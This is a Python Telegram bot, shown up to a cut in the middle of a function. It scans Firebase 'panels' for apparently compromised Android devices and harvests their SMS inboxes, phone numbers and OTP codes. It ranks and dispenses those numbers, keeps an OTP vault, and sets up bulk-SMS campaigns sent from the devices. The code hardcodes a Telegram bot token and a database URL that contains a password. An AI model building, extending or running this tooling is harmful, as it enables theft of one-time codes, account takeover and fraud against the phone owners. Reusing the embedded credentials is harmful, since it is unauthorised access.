#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Fresh Number & Real-Time OTP Pro V6 (@sheiin_coupoonBot)
========================================================
Ultra-Smooth Heavy-Duty Engine:
1. ⚡ 2x Faster Online-First Scanner + Cached Root/Subpath Map:
   - Remembers alive panel roots (clients/devices/users) & SMS subpaths + skips HTTP 423/401.
   - Smooth in-place progress bar on manual Re-Scan (zero chat spam).
2. 🕒 Strict IST (+05:30) Timestamp & Future-Spam Guard:
   - Rejects future timestamps (> now + 60s) & pinned spam keys (zzzz_pinned).
   - Ranks strictly newest valid IST SMS first across ALL live online devices.
3. 🔥 Heavy Pro Features:
   - 📦 Batch 5 Extract + 1-Tap "Stream All 5 Simultaneously".
   - 🔍 Instant Global SMS Search across all 1,600+ online devices in <5ms.
   - 🏷 Service Radar (Hot Senders live leaderboard + 1-tap Exclude/Only Match rule).
   - 📊 Full Paginated Live Rank Browser (browse all 690+ live numbers cleanly).
   - 🔑 Persistent Live OTP Vault + 📥 One-Click .txt Export (Live Numbers & OTPs).
   - ⚡ Auto-Stream on Extract + Auto-Idle Stream Expiry.
4. 🎯 Custom Sender & Message Filter Engine + Full ReplyKeyboard Dashboard.
"""

import os
import re
import io
import csv
import html
import json
import time
import base64
import asyncio
import logging
import zipfile
import threading
import xml.etree.ElementTree as ET
from datetime import datetime, timezone, timedelta
from typing import Any, Dict, List, Optional, Set, Tuple

import aiohttp
import telebot
from telebot import types
from telebot.apihelper import ApiTelegramException

# ─── CONFIG & TIMEZONE ───────────────────────────────────────────────────────
IST = timezone(timedelta(hours=5, minutes=30))
SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))

BOT_TOKEN = os.getenv(
    "BOT_TOKEN",
    os.getenv("TELEGRAM_BOT_TOKEN", "8642694135:AAGQVebkZ0MqrWtCexkdyOg-0Ax17QMCIbM")
).strip()
ADMIN_USER_ID = int(os.getenv("ADMIN_ID", os.getenv("ADMIN_USER_ID", "7837935671")))
DATABASE_URL = os.getenv(
    "DATABASE_URL",
    "postgresql://neondb_owner:npg_50dXhxLRAWlk@ep-broad-dream-biz67ihq-pooler.c-5.ap-southeast-1.aws.neon.tech/neondb?sslmode=require"
).strip()

STORE_FILE = os.path.join(SCRIPT_DIR, "fresh_store.json")
PANELS_FILE = os.path.join(SCRIPT_DIR, "panels.txt")
DEVS_FILE = os.path.join(SCRIPT_DIR, "devs.json")
USED_NUMBERS_FILE = os.path.join(SCRIPT_DIR, "used_fresh_numbers.txt")

if not BOT_TOKEN:
    raise RuntimeError("BOT_TOKEN / TELEGRAM_BOT_TOKEN missing!")

# ─── LOGGING ─────────────────────────────────────────────────────────────────
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(message)s"
)
logger = logging.getLogger("FreshOTPPro")

bot = telebot.TeleBot(BOT_TOKEN)

# ─── REGEX & CONSTANTS ───────────────────────────────────────────────────────
PHONE_RE = re.compile(r"\b(?:\+91|91|0)?([6-9]\d{9})\b")
OTP_RE = re.compile(r"\b(\d{4,8})\b")
SEVEN_DIGIT_RE = re.compile(r"\b\d{7}\b")
BGCITY_KEYWORDS = ("bgcity", "bigcity", "big city", "bigbon", "big bon")
CARRIER_PHONE_RE = re.compile(
    r"(?:jio(?:\s*number|\s*no)?|airtel(?:\s*number|\s*no)?|mobile(?:\s*number|\s*no)?|number|recharge(?:\s*on|\s*for)?|for|on|quota\s*on)\s*[:\-]?\s*([6-9]\d{9})\b",
    re.I
)
PHONE_PATTERNS_WEIGHTED = [
    (re.compile(r"(?:phone|mobile|number|mob|no)[\s:]*(?:\+?91[\s-]?)?([6-9]\d{9})", re.I), 15),
    (re.compile(r"\b(?:\+91|91|0)?([6-9]\d{9})\b"), 10),
    (re.compile(r"[^0-9]([6-9]\d{9})[^0-9]"), 5),
]
OTP_EXTRACT_PATTERNS = [
    re.compile(r"(?:otp|code|pin|verification|passcode|key)[^\d]{0,20}(\d{4,8})", re.I),
    re.compile(r"\b(\d{4,8})\b"),
]

ROOT_KEYS = ["clients", "devices", "users", "Clients", "Devices", "client", "device", "phones", "mobiles"]
SMS_SUBPATHS = ["messages", "sms", "inbox", "Sms", "SMS", "callLogs", "calls", "notifications", "receivedSms", "smsList"]
ONLINE_STATUS_FIELDS = ("status", "online", "isOnline", "connected", "active")
ONLINE_TRUE_VALUES = {"true", "1", "online", "connected", "active", "yes"}
FUTURE_SKEW_MS = 60_000.0  # Drop messages >60s ahead of real IST time

# ─── GLOBAL STATE ────────────────────────────────────────────────────────────
STORE: Dict[str, Any] = {
    "panels": [],                  # list of "https://xxx.firebaseio.com/" or "url|||auth_key"
    "bigbon_filter": False,        # 7-digit BGCity/Bigbon exclude toggle
    "custom_filters": [],          # list of {"id","name","sender","msg","mode","is_regex","enabled"}
    "prewarm_target": 25,          # ready buffer count
    "concurrency": 120,            # optimal TLS concurrency (avoids socket/DNS saturation)
    "online_only": True,           # STRICT online devices only
    "multi_stream": True,          # allow concurrent live OTP streams
    "auto_stream": False,          # auto-start live OTP stream right on Extract
    "stream_timeout_min": 15,      # auto-stop idle live streams after N min (0 = never)
    "auto_prewarm": True,          # keep background auto-rescan active
    "bulk_templates": [
        {"id": "tpl_1", "name": "Weekend Sale", "body": "Hi {{name}}, enjoy 25% OFF today! Reply STOP to opt-out."},
        {"id": "tpl_2", "name": "VIP Reward", "body": "Hello {{name}}, exclusive VIP voucher unlocked for {{phone}}! Reply STOP to opt-out."},
    ],
    "last_chat_id": None,
}

DATA_LOCK = threading.RLock()
STORE_SAVE_LOCK = threading.Lock()
LIVE_LOCK = threading.Lock()

USED_NUMBERS: Set[str] = set()
BULK_OPT_OUTS: Set[str] = set()
CLAIMED_POOL: List[Dict[str, Any]] = []
OTP_VAULT: List[Dict[str, Any]] = []
SENT_SMS_LOG: List[Dict[str, Any]] = []
BULK_CAMPAIGNS: List[Dict[str, Any]] = []
BULK_SCHEDULED_JOBS: List[Dict[str, Any]] = []
BULK_LAST_REPORT: List[Dict[str, Any]] = []
RANKED_DEVICES: List[Dict[str, Any]] = []
ALL_ONLINE_CACHE: List[Dict[str, Any]] = []
PREWARMED_QUEUE: List[Dict[str, Any]] = []

PANEL_ROOT_CACHE: Dict[str, str] = {}
PANEL_SUBPATH_CACHE: Dict[str, str] = {}
LOCKED_PANELS: Set[str] = set()
TARGET_REGISTRY: Dict[str, Dict[str, Any]] = {}
TARGET_SEQ = 100

IS_SCANNING = False
LAST_SCAN_TIME = 0.0
LAST_SCAN_DURATION = 0.0
CURRENT_CHAT_ID: Optional[int] = None
DASHBOARD_MSG_ID: Optional[int] = None
LIVE_QUEUE: List[str] = []

SCAN_PROGRESS = {
    "phase": "Idle",
    "done": 0,
    "total": 0,
}

ACTIVE_STREAMS: Dict[str, Dict[str, Any]] = {}
BULK_SMS_STATE: Dict[str, Any] = {
    "running": False,
    "stop_flag": False,
    "sent": 0,
    "failed": 0,
    "total": 0,
}
ENGINE_LOOP: Optional[asyncio.AbstractEventLoop] = None
ENGINE_THREAD: Optional[threading.Thread] = None
ENGINE_INSTANCE: Optional["FreshEngine"] = None

STATS = {
    "alive_panels": 0,
    "locked_panels": 0,
    "error_panels": 0,
    "total_online_raw": 0,
    "total_live_numbers": 0,
    "dispensed": 0,
    "live_otps": 0,
    "live_sms": 0,
    "filtered_out": 0,
    "future_skipped": 0,
    "scans_completed": 0,
}

_states: Dict[int, dict] = {}
_state_lock = threading.Lock()


def set_state(uid: int, **data):
    with _state_lock:
        _states[uid] = data


def get_state(uid: int) -> dict:
    with _state_lock:
        return dict(_states.get(uid, {}))


def pop_state(uid: int) -> Optional[dict]:
    with _state_lock:
        return _states.pop(uid, None)


def ib(text: str, callback_data: Optional[str] = None, style: Optional[str] = None, url: Optional[str] = None):
    kwargs: Dict[str, Any] = {}
    if callback_data is not None:
        kwargs["callback_data"] = callback_data
    if style is not None:
        kwargs["style"] = style
    if url is not None:
        kwargs["url"] = url
    return types.InlineKeyboardButton(text=text, **kwargs)


def add_to_queue(msg: str):
    logger.info(msg)
    with LIVE_LOCK:
        LIVE_QUEUE.append(msg)
        if len(LIVE_QUEUE) > 30:
            LIVE_QUEUE.pop(0)


# ─── TELEGRAM SAFE SENDERS (SPAM-FREE) ───────────────────────────────────────
def safe_send_message(chat_id, text, **kwargs):
    for attempt in range(2):
        try:
            return bot.send_message(chat_id, text, **kwargs)
        except ApiTelegramException as e:
            if getattr(e, "error_code", None) == 429:
                retry = getattr(e, "result_json", {}).get("parameters", {}).get("retry_after", 3)
                logger.warning(f"429 Rate Limit on send_message: wait {retry}s")
                if retry <= 6 and attempt == 0:
                    time.sleep(retry + 0.5)
                    continue
            if "can't parse entities" in str(e).lower() and kwargs.get("parse_mode"):
                clean_kwargs = dict(kwargs)
                clean_kwargs.pop("parse_mode", None)
                plain = re.sub(r"<[^>]+>", "", text)
                try:
                    return bot.send_message(chat_id, plain, **clean_kwargs)
                except Exception:
                    pass
            logger.error(f"Telegram send_message failed: {e}")
            break
        except Exception as ex:
            logger.error(f"Unexpected send_message error: {ex}")
            break
    return None


def safe_edit_or_send(chat_id, message_id, text, reply_markup=None, parse_mode="HTML"):
    if message_id:
        try:
            return bot.edit_message_text(
                text, chat_id, message_id,
                parse_mode=parse_mode,
                reply_markup=reply_markup
            )
        except ApiTelegramException as e:
            if "message is not modified" in str(e).lower():
                return None
            if getattr(e, "error_code", None) == 429:
                retry = getattr(e, "result_json", {}).get("parameters", {}).get("retry_after", 3)
                if retry <= 5:
                    time.sleep(retry + 0.5)
                    try:
                        return bot.edit_message_text(
                            text, chat_id, message_id,
                            parse_mode=parse_mode,
                            reply_markup=reply_markup
                        )
                    except Exception:
                        pass
            logger.debug(f"edit_message_text fallback: {e}")
        except Exception as ex:
            logger.debug(f"edit_message_text exception: {ex}")
    return safe_send_message(chat_id, text, parse_mode=parse_mode, reply_markup=reply_markup)


# ─── PARSERS & IST TIMESTAMP ENGINE ──────────────────────────────────────────
def clean_phone(val: Any) -> Optional[str]:
    if not val:
        return None
    s = str(val).strip()
    m = PHONE_RE.search(s)
    if m:
        return m.group(1)
    digits = re.sub(r"\D", "", s)
    if len(digits) == 10 and digits[0] in "6789":
        return digits
    if len(digits) == 12 and digits.startswith("91") and digits[2] in "6789":
        return digits[2:]
    if len(digits) == 11 and digits.startswith("0") and digits[1] in "6789":
        return digits[1:]
    return None


def extract_otp(text: str) -> Optional[str]:
    if not text:
        return None
    for rx in OTP_EXTRACT_PATTERNS:
        m = rx.search(text)
        if m:
            return m.group(1)
    return None


def _is_future_ts(ts_ms: float, now_ms: Optional[float] = None) -> bool:
    if not ts_ms or ts_ms <= 0:
        return False
    ref = now_ms if now_ms is not None else (time.time() * 1000.0)
    return ts_ms > (ref + FUTURE_SKEW_MS)


def get_msg_timestamp_ms(m: dict, mid: str = "", now_ms: Optional[float] = None) -> float:
    mid_low = str(mid or "").lower()
    if mid_low.startswith("zzzz") or mid_low.startswith("__") or "pinned" in mid_low:
        return 0.0

    ref_now = now_ms if now_ms is not None else (time.time() * 1000.0)
    candidates: List[float] = []

    dt_str = str(m.get("dateTime", "") or m.get("datetime", "")).strip()
    if dt_str:
        clean_dt = dt_str.replace(" | ", " ").strip().upper()
        for fmt in ("%d-%m-%Y %I:%M %p", "%d-%m-%Y %I:%M:%S %p", "%d/%m/%Y %I:%M %p", "%Y-%m-%d %H:%M:%S"):
            try:
                dt = datetime.strptime(clean_dt, fmt).replace(tzinfo=IST)
                candidates.append(dt.timestamp() * 1000.0)
                break
            except Exception:
                pass

    for k in ("timestamp", "time", "date"):
        val = m.get(k)
        if isinstance(val, (int, float)) and val > 0:
            candidates.append(float(val * 1000 if val < 10000000000 else val))
        elif isinstance(val, str) and val.isdigit():
            iv = int(val)
            if iv > 1000000000:
                candidates.append(float(iv * 1000 if iv < 10000000000 else iv))

    if mid and str(mid).isdigit():
        iv = int(mid)
        if iv > 1000000000:
            candidates.append(float(iv * 1000 if iv < 10000000000 else iv))

    saw_future = False
    for ts in candidates:
        if _is_future_ts(ts, ref_now):
            saw_future = True
            continue
        if ts > 0:
            return ts

    if saw_future:
        STATS["future_skipped"] += 1
    return 0.0


def format_msg_time(ts_ms: float) -> Tuple[str, str]:
    now_ms = time.time() * 1000.0
    if not ts_ms or ts_ms <= 0 or _is_future_ts(ts_ms, now_ms):
        return "Unknown", "N/A"
    diff_sec = max(0.0, (now_ms - ts_ms) / 1000.0)
    if diff_sec < 60:
        rel = f"{int(diff_sec)}s ago"
    elif diff_sec < 3600:
        rel = f"{diff_sec / 60.0:.1f}m ago"
    elif diff_sec < 86400:
        rel = f"{diff_sec / 3600.0:.1f}h ago"
    else:
        rel = f"{diff_sec / 86400.0:.1f}d ago"
    exact = datetime.fromtimestamp(ts_ms / 1000.0, tz=IST).strftime("%I:%M:%S %p IST")
    return rel, exact


def _parse_panel_entry(entry: str) -> Tuple[str, str]:
    raw = (entry or "").strip()
    if "|||" in raw:
        u, k = raw.split("|||", 1)
        return u.strip().rstrip("/"), k.strip()
    return raw.rstrip("/"), ""


def _fb_url(base: str, path: str, key: str = "", query: str = "") -> str:
    url = f"{base.rstrip('/')}/{path.lstrip('/')}"
    params = []
    if query:
        params.append(query.lstrip("?&"))
    if key:
        params.append(f"auth={key}")
    if params:
        url += "?" + "&".join(params)
    return url


def extract_firebase_entries(raw_text: str) -> List[str]:
    if not raw_text:
        return []
    found = []
    seen_bases = set()

    for line in raw_text.splitlines():
        l = line.strip()
        if not l or l.startswith("#"):
            continue
        if "|||" in l:
            u_part, k_part = l.split("|||", 1)
            m = re.search(
                r"([a-zA-Z0-9][-a-zA-Z0-9_.]*?(?:\.firebaseio\.com|\.firebasedatabase\.app))",
                u_part, re.I
            )
            if m:
                base = f"https://{m.group(1).lower()}/"
                entry = f"{base}|||{k_part.strip()}" if k_part.strip() else base
                if base not in seen_bases:
                    seen_bases.add(base)
                    found.append(entry)
                continue

        if "?s=" in l or "&s=" in l:
            try:
                sep = "?s=" if "?s=" in l else "&s="
                s = l.split(sep, 1)[1].split("&")[0]
                s += "=" * ((4 - len(s) % 4) % 4)
                dec = base64.b64decode(s).decode("utf-8", errors="ignore").split("|")[0].strip().lower()
                m = re.search(
                    r"([a-zA-Z0-9][-a-zA-Z0-9_.]*?(?:\.firebaseio\.com|\.firebasedatabase\.app))",
                    dec, re.I
                )
                if m:
                    base = f"https://{m.group(1).lower()}/"
                    if base not in seen_bases:
                        seen_bases.add(base)
                        found.append(base)
            except Exception:
                pass

    pattern = re.compile(
        r"(?:https?://)?([a-zA-Z0-9][-a-zA-Z0-9_.]*?(?:\.firebaseio\.com|\.firebasedatabase\.app))(?::\d+)?(?:[/?#\s\"'';,><)\]}]|$)",
        re.I
    )
    for host in pattern.findall(raw_text):
        h = host.strip().lower()
        if h.endswith(".firebaseio.com") or h.endswith(".firebasedatabase.app"):
            base = f"https://{h}/"
            if base not in seen_bases:
                seen_bases.add(base)
                found.append(base)

    return found


def _add_panels_from_text(raw_text: str) -> Tuple[int, int, int]:
    entries = extract_firebase_entries(raw_text)
    if not entries:
        return 0, 0, 0

    with DATA_LOCK:
        existing_bases = {_parse_panel_entry(p)[0].lower() for p in STORE["panels"]}
        added = 0
        dupes = 0
        for e in entries:
            base = _parse_panel_entry(e)[0].lower()
            if base not in existing_bases:
                STORE["panels"].append(e)
                existing_bases.add(base)
                LOCKED_PANELS.discard(base)
                added += 1
            else:
                dupes += 1

    if added > 0:
        save_store()
        _sync_panels_txt_file()
    return added, dupes, len(entries)


def _sync_panels_txt_file():
    try:
        with DATA_LOCK:
            panels = list(STORE.get("panels", []))
        with open(PANELS_FILE, "w", encoding="utf-8") as f:
            for p in panels:
                f.write(p + "\n")
    except Exception:
        pass


def _is_online(dev: dict) -> bool:
    if not isinstance(dev, dict):
        return False
    for field in ONLINE_STATUS_FIELDS:
        raw = dev.get(field)
        if raw is None:
            continue
        if isinstance(raw, bool):
            return raw
        if isinstance(raw, int):
            return raw == 1
        if str(raw).lower().strip() in ONLINE_TRUE_VALUES:
            return True
    return False


def extract_carrier_from_client(dev: dict) -> str:
    if not isinstance(dev, dict):
        return "N/A"
    for k in ("carrier", "networkOperator", "simOperator", "operatorName", "operator", "networkName", "simName", "network"):
        val = dev.get(k)
        if val and str(val).strip() and str(val).strip().lower() not in ("unknown", "null", "none"):
            return str(val).strip()[:18]
    sims = dev.get("sims")
    if isinstance(sims, list) and sims and isinstance(sims[0], dict):
        for k in ("carrierName", "displayName", "operator"):
            val = sims[0].get(k)
            if val:
                return str(val).strip()[:18]
    return "N/A"


def extract_phone_from_client_dict(dev: dict) -> Optional[str]:
    if not isinstance(dev, dict):
        return None
    for k in ("phoneNumber", "phone", "mobile", "mobNo", "mob_no", "number", "msisdn", "subId"):
        p = clean_phone(dev.get(k))
        if p:
            return p
    sims = dev.get("sims")
    if isinstance(sims, list):
        for s in sims[:2]:
            if isinstance(s, dict):
                for k in ("phoneNumber", "number", "phone", "mobile", "mobNo"):
                    p = clean_phone(s.get(k))
                    if p:
                        return p
    elif isinstance(sims, dict):
        for s in list(sims.values())[:2]:
            if isinstance(s, dict):
                for k in ("phoneNumber", "number", "phone", "mobile", "mobNo"):
                    p = clean_phone(s.get(k))
                    if p:
                        return p
    return None


def extract_phone_from_messages(msgs_data) -> Optional[str]:
    counts: Dict[str, int] = {}
    items = msgs_data.values() if isinstance(msgs_data, dict) else (msgs_data if isinstance(msgs_data, list) else [])
    for msg in items:
        if not isinstance(msg, dict):
            continue
        recv = clean_phone(msg.get("receivedOn"))
        if recv:
            counts[recv] = counts.get(recv, 0) + 25
        text = str(msg.get("body") or msg.get("message") or msg.get("text") or msg.get("content") or "")
        cm = CARRIER_PHONE_RE.search(text)
        if cm:
            cp = clean_phone(cm.group(1))
            if cp:
                counts[cp] = counts.get(cp, 0) + 20
        for pat, score in PHONE_PATTERNS_WEIGHTED:
            for num in pat.findall(text):
                p = clean_phone(num)
                if p:
                    counts[p] = counts.get(p, 0) + score
    if not counts:
        return None
    return max(counts, key=counts.__getitem__)


def parse_messages_list(msgs_raw, include_future: bool = False) -> List[Tuple[float, str, str, str, dict]]:
    items: List[Tuple[float, str, str, str, dict]] = []
    if isinstance(msgs_raw, dict):
        iterable = msgs_raw.items()
    elif isinstance(msgs_raw, list):
        iterable = [(str(idx), v) for idx, v in enumerate(msgs_raw) if v is not None]
    else:
        return items

    now_ms = time.time() * 1000.0
    for mid, m in iterable:
        if not isinstance(m, dict):
            continue
        mid_s = str(mid)
        mid_low = mid_s.lower()
        if not include_future and (mid_low.startswith("zzzz") or mid_low.startswith("__") or "pinned" in mid_low):
            continue
        sender = str(m.get("sender") or m.get("from") or m.get("address") or "UNKNOWN").strip()
        body = str(m.get("message") or m.get("body") or m.get("text") or m.get("content") or "").strip()
        ts_ms = get_msg_timestamp_ms(m, mid_s, now_ms=now_ms)
        if not include_future and ts_ms <= 0:
            continue
        items.append((ts_ms, mid_s, sender, body, m))

    items.sort(key=lambda x: x[0], reverse=True)
    return items


# ─── FILTER ENGINE (SENDER + MESSAGE + SERVICE RADAR + SEARCH) ────────────────
def message_has_bgcity_7digit_otp(m: dict) -> bool:
    if not isinstance(m, dict):
        return False
    body = str(m.get("message") or m.get("body") or m.get("text") or m.get("content") or "").strip()
    sender = str(m.get("sender") or m.get("from") or m.get("address") or "").strip()
    comb = (sender + " " + body).lower()
    if any(kw in comb for kw in BGCITY_KEYWORDS):
        if SEVEN_DIGIT_RE.search(body):
            return True
        otp = extract_otp(body)
        if otp and len(otp) == 7 and otp.isdigit():
            return True
    return False


def _match_field_pattern(pattern_str: str, value: str, is_regex: bool = False) -> bool:
    pat = (pattern_str or "").strip()
    if not pat or pat.lower() in ("*", "any", "all"):
        return True

    target = value or ""
    if pat.lower().startswith("re:"):
        is_regex = True
        pat = pat[3:].strip()
        if not pat:
            return True

    if is_regex:
        try:
            return bool(re.search(pat, target, re.I))
        except re.error:
            return pat.lower() in target.lower()

    tokens = [t.strip().lower() for t in re.split(r"[,|]", pat) if t.strip()]
    if not tokens:
        return True
    t_low = target.lower()
    return any(tok in t_low for tok in tokens)


def evaluate_device_filters(
    parsed_msgs: List[Tuple[float, str, str, str, dict]],
    bigbon_active: Optional[bool] = None,
    custom_filters: Optional[List[dict]] = None
) -> Tuple[bool, str]:
    if bigbon_active is None:
        bigbon_active = bool(STORE.get("bigbon_filter", False))
    if custom_filters is None:
        with DATA_LOCK:
            custom_filters = [dict(r) for r in STORE.get("custom_filters", []) if r.get("enabled", True)]
    else:
        custom_filters = [r for r in custom_filters if r.get("enabled", True)]

    if bigbon_active:
        for _, _, _, _, m in parsed_msgs:
            if message_has_bgcity_7digit_otp(m):
                return False, "Bigbon 7D Exclude"

    for rule in custom_filters:
        r_sender = rule.get("sender", "*")
        r_msg = rule.get("msg", "*")
        r_mode = rule.get("mode", "exclude")
        r_regex = bool(rule.get("is_regex", False))
        r_name = rule.get("name") or f"{r_sender} | {r_msg}"

        matched = False
        for _, _, sender, body, _ in parsed_msgs:
            if _match_field_pattern(r_sender, sender, r_regex) and _match_field_pattern(r_msg, body, r_regex):
                matched = True
                break

        if r_mode == "exclude" and matched:
            return False, f"Excluded: {r_name}"
        if r_mode == "only" and not matched:
            return False, f"Missing Match: {r_name}"

    return True, "PASS"


def get_active_filters_summary() -> str:
    bb_on = STORE.get("bigbon_filter", False)
    with DATA_LOCK:
        active_rules = [r for r in STORE.get("custom_filters", []) if r.get("enabled", True)]
    parts = []
    if bb_on:
        parts.append("🎯 Bigbon 7D")
    for r in active_rules[:3]:
        icon = "🚫" if r.get("mode", "exclude") == "exclude" else "✅"
        parts.append(f"{icon} {html.escape(r.get('name', 'Rule'))}")
    if len(active_rules) > 3:
        parts.append(f"+{len(active_rules) - 3} more")
    return ", ".join(parts) if parts else "None (All Online Pass)"


def rebuild_filtered_pools_from_cache():
    with DATA_LOCK:
        cached = list(ALL_ONLINE_CACHE)
        used = set(USED_NUMBERS)
        new_ranked: List[Dict[str, Any]] = []
        filtered_cnt = 0

        for item in cached:
            phone = item.get("phone")
            if not phone or phone in used:
                continue
            parsed_msgs = item.get("parsed_msgs", [])
            ok, _ = evaluate_device_filters(parsed_msgs)
            if not ok:
                filtered_cnt += 1
                continue
            new_ranked.append(item)

        new_ranked.sort(key=lambda x: x.get("last_msg_ts", 0.0), reverse=True)
        RANKED_DEVICES[:] = new_ranked
        PREWARMED_QUEUE[:] = new_ranked[:max(5, int(STORE.get("prewarm_target", 25)))]
        STATS["filtered_out"] = filtered_cnt
        STATS["total_live_numbers"] = len(new_ranked)


def search_global_online_cache(query_str: str, limit: int = 12) -> List[Tuple[Dict[str, Any], str, str, float]]:
    """
    Instant <5ms search across all cached online devices by phone, carrier, sender, or SMS text.
    Returns list of (device_dict, matched_sender, matched_snippet, matched_ts).
    """
    q = (query_str or "").strip().lower()
    if not q:
        return []
    hits: List[Tuple[Dict[str, Any], str, str, float]] = []
    with DATA_LOCK:
        pool = list(ALL_ONLINE_CACHE)

    for dev in pool:
        phone = dev.get("phone", "")
        carrier = str(dev.get("vitality", {}).get("carrier", ""))
        if q in phone.lower() or q in carrier.lower():
            pmsgs = dev.get("parsed_msgs", [])
            top_s = pmsgs[0][2] if pmsgs else "DEVICE"
            top_b = pmsgs[0][3][:80] if pmsgs else f"Carrier: {carrier}"
            top_ts = pmsgs[0][0] if pmsgs else dev.get("last_msg_ts", 0.0)
            hits.append((dev, top_s, top_b, top_ts))
            continue
        for ts_ms, _, sender, body, _ in dev.get("parsed_msgs", []):
            if q in sender.lower() or q in body.lower():
                hits.append((dev, sender, body[:90], ts_ms))
                break

    hits.sort(key=lambda x: x[3], reverse=True)
    return hits[:limit]


def compute_service_radar(hours_back: int = 24, top_n: int = 12) -> List[Tuple[str, int]]:
    """Counts unique online devices receiving each SMS sender in last N hours (<5ms)."""
    cutoff = (time.time() * 1000.0) - (hours_back * 3600.0 * 1000.0)
    sender_counts: Dict[str, Set[str]] = {}
    with DATA_LOCK:
        pool = list(ALL_ONLINE_CACHE)
    for dev in pool:
        ph = dev.get("phone")
        if not ph:
            continue
        for ts_ms, _, sender, _, _ in dev.get("parsed_msgs", []):
            if ts_ms < cutoff:
                continue
            s_clean = re.sub(r"[^A-Za-z0-9@._-]", "", sender.upper())[:16]
            if not s_clean or s_clean == "UNKNOWN":
                continue
            # Normalize Indian DLT headers like TX-BIGBKT-S -> BIGBKT
            parts = [p for p in s_clean.split("-") if len(p) >= 3]
            label = max(parts, key=len) if parts else s_clean
            sender_counts.setdefault(label, set()).add(ph)

    ranked = sorted(((k, len(v)) for k, v in sender_counts.items()), key=lambda x: -x[1])
    return ranked[:top_n]


# ─── NEON POSTGRESQL + LOCAL PERSISTENCE ─────────────────────────────────────
def get_db_connection():
    if not DATABASE_URL:
        return None
    try:
        import psycopg2
        return psycopg2.connect(DATABASE_URL)
    except Exception as e:
        logger.debug(f"PostgreSQL connect error: {e}")
        return None


def init_db():
    conn = get_db_connection()
    if not conn:
        logger.warning("⚠️ PostgreSQL unavailable, using local JSON fallback.")
        return
    try:
        with conn.cursor() as cur:
            cur.execute("""
                CREATE TABLE IF NOT EXISTS fresh_bot_store (
                    id VARCHAR(50) PRIMARY KEY,
                    data JSONB NOT NULL,
                    updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                );
                CREATE TABLE IF NOT EXISTS fresh_claimed_pool (
                    phone VARCHAR(20) PRIMARY KEY,
                    cid TEXT DEFAULT '',
                    panel TEXT DEFAULT '',
                    badge TEXT DEFAULT '',
                    battery TEXT DEFAULT 'N/A',
                    model TEXT DEFAULT 'Android',
                    claimed_at DOUBLE PRECISION DEFAULT 0,
                    updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                );
                CREATE TABLE IF NOT EXISTS fresh_used_numbers (
                    phone VARCHAR(20) PRIMARY KEY,
                    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                );
                CREATE TABLE IF NOT EXISTS fresh_otp_vault (
                    id SERIAL PRIMARY KEY,
                    phone VARCHAR(20) NOT NULL,
                    sender TEXT DEFAULT '',
                    otp VARCHAR(32) DEFAULT '',
                    body TEXT DEFAULT '',
                    ts_ist VARCHAR(40) DEFAULT '',
                    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                );
                CREATE TABLE IF NOT EXISTS fresh_sent_sms (
                    id SERIAL PRIMARY KEY,
                    from_phone VARCHAR(20) NOT NULL,
                    to_phone VARCHAR(30) NOT NULL,
                    sim_slot INTEGER DEFAULT 0,
                    message TEXT DEFAULT '',
                    panel TEXT DEFAULT '',
                    status TEXT DEFAULT '',
                    ts_ist VARCHAR(40) DEFAULT '',
                    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                );
                CREATE TABLE IF NOT EXISTS fresh_bulk_optouts (
                    phone VARCHAR(20) PRIMARY KEY,
                    reason TEXT DEFAULT 'manual',
                    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                );
                CREATE TABLE IF NOT EXISTS fresh_bulk_campaigns (
                    id SERIAL PRIMARY KEY,
                    sender_mode TEXT DEFAULT 'single',
                    total_targets INTEGER DEFAULT 0,
                    sent_count INTEGER DEFAULT 0,
                    failed_count INTEGER DEFAULT 0,
                    skipped_optout INTEGER DEFAULT 0,
                    duration_sec DOUBLE PRECISION DEFAULT 0,
                    preview TEXT DEFAULT '',
                    ts_ist VARCHAR(40) DEFAULT '',
                    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                );
            """)
        conn.commit()
        logger.info("✅ Neon PostgreSQL tables verified for Fresh Number & OTP Pro V6.")
    except Exception as e:
        logger.error(f"Database init error: {e}")
    finally:
        conn.close()


def _import_legacy_local_files():
    changed = False
    with DATA_LOCK:
        if not STORE["panels"] and os.path.exists(PANELS_FILE):
            try:
                with open(PANELS_FILE, "r", encoding="utf-8", errors="ignore") as f:
                    added, _, _ = _add_panels_from_text(f.read())
                if added > 0:
                    changed = True
            except Exception:
                pass
        if os.path.exists(USED_NUMBERS_FILE):
            try:
                with open(USED_NUMBERS_FILE, "r", encoding="utf-8") as f:
                    for line in f:
                        p = clean_phone(line.strip())
                        if p:
                            USED_NUMBERS.add(p)
            except Exception:
                pass
        STORE["online_only"] = True
    if changed:
        save_store()


def load_store():
    global CURRENT_CHAT_ID, CLAIMED_POOL, USED_NUMBERS, OTP_VAULT, SENT_SMS_LOG, BULK_OPT_OUTS, BULK_CAMPAIGNS
    loaded_from_db = False
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute("SELECT data FROM fresh_bot_store WHERE id = 'fresh_main_store';")
                row = cur.fetchone()
                if row and row[0]:
                    data = row[0]
                    with DATA_LOCK:
                        for k, v in data.items():
                            if k in STORE:
                                STORE[k] = v
                    if STORE.get("last_chat_id") and not CURRENT_CHAT_ID:
                        CURRENT_CHAT_ID = STORE.get("last_chat_id")
                    loaded_from_db = True

                cur.execute("SELECT phone FROM fresh_used_numbers;")
                with DATA_LOCK:
                    for ur in cur.fetchall():
                        if ur[0]:
                            USED_NUMBERS.add(ur[0])

                cur.execute("""
                    SELECT phone, cid, panel, badge, battery, model, claimed_at
                    FROM fresh_claimed_pool
                    ORDER BY claimed_at DESC
                    LIMIT 30;
                """)
                crows = cur.fetchall()
                with DATA_LOCK:
                    CLAIMED_POOL = [
                        {
                            "phone": r[0],
                            "cid": r[1] or "",
                            "panel": r[2] or "",
                            "claimed_at": float(r[6] or time.time()),
                            "vitality": {
                                "badge": r[3] or "🟢 Online",
                                "battery": r[4] or "N/A",
                                "model": r[5] or "Android",
                                "carrier": "N/A",
                                "online": True,
                                "last_ts": 0.0,
                                "msg_count": 0,
                            },
                        }
                        for r in crows
